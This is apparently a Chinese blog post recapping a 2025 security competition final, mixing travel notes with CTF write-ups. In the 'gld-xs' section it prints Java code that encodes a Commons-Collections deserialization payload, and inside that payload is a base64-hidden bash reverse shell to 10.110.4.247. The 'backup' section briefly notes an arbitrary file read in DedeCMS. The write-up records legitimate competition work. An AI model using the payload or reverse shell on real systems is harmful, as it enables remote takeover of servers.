---
title: 2025 软件赛决赛 记录
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2025/05/20/2025%20%E8%BD%AF%E4%BB%B6%E8%B5%9B%E6%80%BB%E5%86%B3%E8%B5%9B%E8%AE%B0%E5%BD%95
published_at: '2025-05-19'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: 2025 软件赛决赛 记录 有段时间不更新博客了 写博客简单记录一下 day0发动铁锭大战五小时火车 落地湖南长沙 金华这段时间一直在下雨，在长沙的天空上看到了久违的阳光 来长沙不吃臭豆腐？ 这个臭豆腐是真的臭啊，感觉就像是走在路边突然被一双雨后的43码大汗脚一脚踩在我的胸口让我无法呼吸
  不过确实好吃。爆浆臭豆腐 da...
license: 版权归原作者所有
content_hash: sha256:c59ad649dc5b1afc1ce8e2fd957f2efacb218c6372913be34aa19152c258caee
---

> **原文标题**：2025 软件赛决赛 记录
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2025/05/20/2025%20%E8%BD%AF%E4%BB%B6%E8%B5%9B%E6%80%BB%E5%86%B3%E8%B5%9B%E8%AE%B0%E5%BD%95>
> **发布日期**：2025-05-19 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 有段时间不更新博客了 写博客简单记录一下

## day0

~~发动铁锭大战五小时火车~~ 落地湖南长沙

金华这段时间一直在下雨，在长沙的天空上看到了久违的阳光

![0a196494ec0ce0d0b3092728a5993604_720](./images/01.webp)

来长沙不吃臭豆腐？ 这个臭豆腐是真的臭啊，~~感觉就像是走在路边突然被一双雨后的43码大汗脚一脚踩在我的胸口让我无法呼吸~~ 不过确实好吃。爆浆臭豆腐

![87853e47030d548d364c63526091a538_720](./images/02.webp)

## day1

正式比赛的一天，赛场不发饭！不发饭！不发饭~~（骂骂咧咧）~~

![28a4221c11f48dfc1ec8aae74ea60c41_720](./images/03.webp)

### backup

签到题目，手快拿了个一血

是一个需要自己安装的dadecms 5.7 p2 这个cms历史漏洞很多。

这里给我们的cms是没有安装的 需要我们自己安装，安装后就是前台后台随便玩了

发现靶机可以通我们自己的机子，尝试直接连接本机的mysql完成安装

接本机启动一个mysql 转发出来

![a9f66724-23f9-403d-8321-581aa3ad2c9c](./images/04.webp)

后台存在任意文件读取 直接读取flag即可

![7a143f70-54e7-46b4-9ad6-d9b6cc7d4804](./images/05.webp)

> 没绷住 5分钟就出了 出题人走过来问我怎么做的。。。。难道这是非预期吗

### gld-xs

> 这题攻击捡了一个二血 防守捡了一个三血

主办方自家的一个cms，我只能说写的一泡构式，这个项目不像是人写的

![image-20250520111815438](./images/06.webp)

从webxml下手 先看路由

![image-20250520111933180](./images/07.webp)

题目给了一个学生权限的用户 可以访问/PublicPrivateShowServlet 路由

![image-20250520112159593](./images/08.webp)

有一个方法是存在反序列化漏洞的

远程是jdk8u441（通过upload那个http发起的请求上看到的），这里存在cc依赖 打cc6 就行了

不过这里存在简单的编码规则 和carbo搞了一会就复原了 直接弹shell即可

```java
package org.example;
 import java.io.*;
 public class Main {
 public static boolean nullOrBlank(final String param) {
 return param == null || param.length() == 0 || "".equals(param.trim()) || "null".equalsIgnoreCase(param.trim());
 }
 public static byte[] encodeKey(final byte[] txt, byte[] encrypt_key) {
 encrypt_key = new MacMD5().CalcMD5(new
String(encrypt_key)).toLowerCase().getBytes();
 byte ctr = 0;
 final byte[] tmp = new byte[txt.length];
 for (int i = 0; i < txt.length; ++i) {
 ctr = (byte) ((ctr == encrypt_key.length) ? 0 : ctr);
 final byte[] array = tmp;
 final int n = i;
 final byte b = txt[i];
 final byte[] array2 = encrypt_key;
 final byte b2 = ctr;
 ++ctr;
 array[n] = (byte) (b ^ array2[b2]);
        }
        return tmp;
    }
    public static byte[] encrypt(final byte[] txt, final byte[] key) {
        final byte[] encrypt_key = "sdfsdfdsfdsfdsfsd".getBytes();
        byte ctr = 0;
        final ByteArrayOutputStream byteOut = new ByteArrayOutputStream();
        for (int i = 0, j = 0; i < txt.length; ++i, j += 2) {
            ctr = (byte) ((ctr == encrypt_key.length) ? 0 : ctr);
            byteOut.write(encrypt_key[ctr]);
            final ByteArrayOutputStream byteArrayOutputStream = byteOut;
            final byte b = txt[i];
            final byte[] array = encrypt_key;
            final byte b2 = ctr;
            ++ctr;
            byteArrayOutputStream.write(b ^ array[b2]);
        }
        return Base64.encodeBytes(encodeKey(byteOut.toByteArray(),
key)).getBytes();
    }
    public static String encrypt(final String txt, final String key) {
        return new String(encrypt(txt.getBytes(), key.getBytes()));
    }
    public static byte[] decrypt(byte[] txt, final byte[] key) {
        txt = encodeKey(Base64.decode(txt, 0, txt.length), key);
        final ByteArrayOutputStream byteOut = new ByteArrayOutputStream();
        for (int i = 0; i < txt.length; ++i) {
            final byte md5 = txt[i];
            byteOut.write(txt[++i] ^ md5);
        }
        return byteOut.toByteArray();
    }
    public static String decrypt(final String txt, final String key) {
        return new String(decrypt(txt.getBytes(), key.getBytes()));
    }
    public String desDecrypt(final String arg) {
        String key = "";
        String filePath = "D:\\untitled\\src\\main\\resources\\system.key";
        if (new File(filePath).exists()) {
            final ObjectInputStream in;
            try {
                in = new ObjectInputStream(new FileInputStream(filePath));
                key = ((String)in.readObject()).substring(0, 12);
                in.close();
            } catch (Exception e) {
                throw new RuntimeException(e);
            }
        }
        if (!nullOrBlank(arg) && "#!@".equals(arg.substring(0, 3))) {
            return decrypt(arg.substring(3), key);
        }
        if (null != arg && arg.length() > 30) {
            return "";
        }
        return arg;
    }
    public String desEncrypt(final String arg) {
        String key = "";
        String filePath = "D:\\untitled\\src\\main\\resources\\system.key";
        if (new File(filePath).exists()) {
            final ObjectInputStream in;
            try {
                in = new ObjectInputStream(new FileInputStream(filePath));
                key = ((String)in.readObject()).substring(0, 12);
                in.close();
            } catch (Exception e) {
                e.printStackTrace();
            }
        }
        if (nullOrBlank(arg)) {
            return arg;
        }
        if (arg.length() > 3 && "#!@".equals(arg.substring(0, 3))) {
            return arg;
        }
        System.out.println(key.length());
        return "#!@" + encrypt(arg, key);
    }
    public static void main(String[] args) {
String payload =
"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABc3IANG9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5rZXl2YWx1ZS5UaWVkTWFwRW50cnmKrdKbOcEf2wIAAkwAA2tleXQAEkxqYXZhL2xhbmcvT2JqZWN0O0wAA21hcHQAD0xqYXZhL3V0aWwvTWFwO3hwdAADYWFhc3IAKm9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5tYXAuTGF6eU1hcG7llIKeeRCUAwABTAAHZmFjdG9yeXQALExvcmcvYXBhY2hlL2NvbW1vbnMvY29sbGVdGlvbnMvVHJhbnNmb3JtZXI7eHBzcgA6b3JnLmFwYWNoZS5jb21tb25zLmNvbGxlY3Rpb25zLmZ1bmN0b3JzLkNoYWluZWRUcmFuc2Zvcm1lcjDHl+woepcEAgABWwANaVRyYW5zZm9ybWVyc3QALVtMb3JnL2FwYWNoZS9jb21tb25zL2NvbGxlY3Rpb25zL1RyYW5zZm9ybWVyO3hwdXIALVtMb3JnLmFwYWNoZS5jb21tb25zLmNvbGxlY3Rpb25zLlRyYW5zZm9ybWVyO71WKvHYNBiZAgAAeHAAAAAEc3IAO29yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5mdW5jdG9ycy5Db25zdGFudFRyYW5zZm9ybWVyWHaQEUECsZQCAAFMAAlpQ29uc3RhbnRxAH4AA3hwdnIAEWphdmEubGFuZy5SdW50aW1lAAAAAAAAAAAAAAB4cHNyADpvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMuZnVuY3RvcnMuSW52b2tlclRyYW5zZm9ybWVyh+j/a3t8zjgCAANbAAVpQXJnc3QAE1tMamF2YS9sYW5nL09iamVjdDtMAAtpTWV0aG9kTmFtZXQAEkxqYXZhL2xhbmcvU3RyaW5nO1sAC2lQYXJhbVR5cGVzdAASW0xqYXZhL2xhbmcvQ2xhc3M7eHB1cgATW0xqYXZhLmxhbmcuT2JqZWN0O5DOWJ8QcylsAgAAeHAAAAACdAAKZ2V0UnVudGltZXB0AAlnZXRNZXRob2R1cgASW0xqYXZhLmxhbmcuQ2xhc3M7qxbXrsvNWpkCAAB4cAAAAAJ2cgAQamF2YS5sYW5nLlN0cmluZ6DwpDh6O7NCAgAAeHB2cQB+ABxzcQB+ABN1cQB+ABgAAAACcHB0AAZpbnZva2V1cQB+ABwAAAACdnIAEGphdmEubGFuZy5PYmplY3QAAAAAAAAAAAAAAHhwdnEAfgAYc3EAfgATdXEAfgAYAAAAAXQAYWJhc2ggLWMge2VjaG8sWW1GemFDQXRhU0ErSmlBdlpHVjJMM1JqY0M4eE1DNHhNVEF1TkM0eU5EY3ZNVEUwTlRFZ01ENG1NUT09fXx7YmFzZTY0LC1kfXx7YmFzaCwtaX10AARleGVjdXEAfgAcAAAAAXEAfgAfc3EAfgAAP0AAAAAAAAx3CAAAABAAAAAAeHh0AANiYmJ4";
 Main instance = new Main();
 String out = instance.desEncrypt(payload);
 System.out.println(out);
 String decrypted = instance.desDecrypt(out);
 System.out.println(decrypted);
 }
 }
```

![9c38b756-dd91-42ac-a6bf-d9eb117fe194](./images/09.webp)

修复方法也简单 过滤一些高危依赖就行

### gld-admin

不知道改咋搞 看样子是权限高了些 然后key改了 不给源代码

应该是打orcl的sql注入 ？ 没时间了我没细细测试

### clot

源码都解压不了。。。做几把

听说存在sqlite注入 mysql一把锁，我吃牛米

最后赛况 3rd

![459671c0e25120c79186158cff863f6b_720](./images/10.webp)

晚上走在湘江的边上吹着风 感觉很有氛围感啊

![a8fd5e9154d7e6049badff469cd9529c_720](./images/11.webp)

![8a610e4780639b4b0b670f5e3f103dc1_720](./images/12.webp)

## day2

又要回到我忠诚的zjnu了吗 怎么还在下雨 不想玩了

## End.

最后感谢inkey师傅的投喂

![da938d86c6678c2b4c75dbae9c46066b_720](./images/13.webp)

> 今天是520 希望大家都能找到心仪之人！
>
> 我的呢。
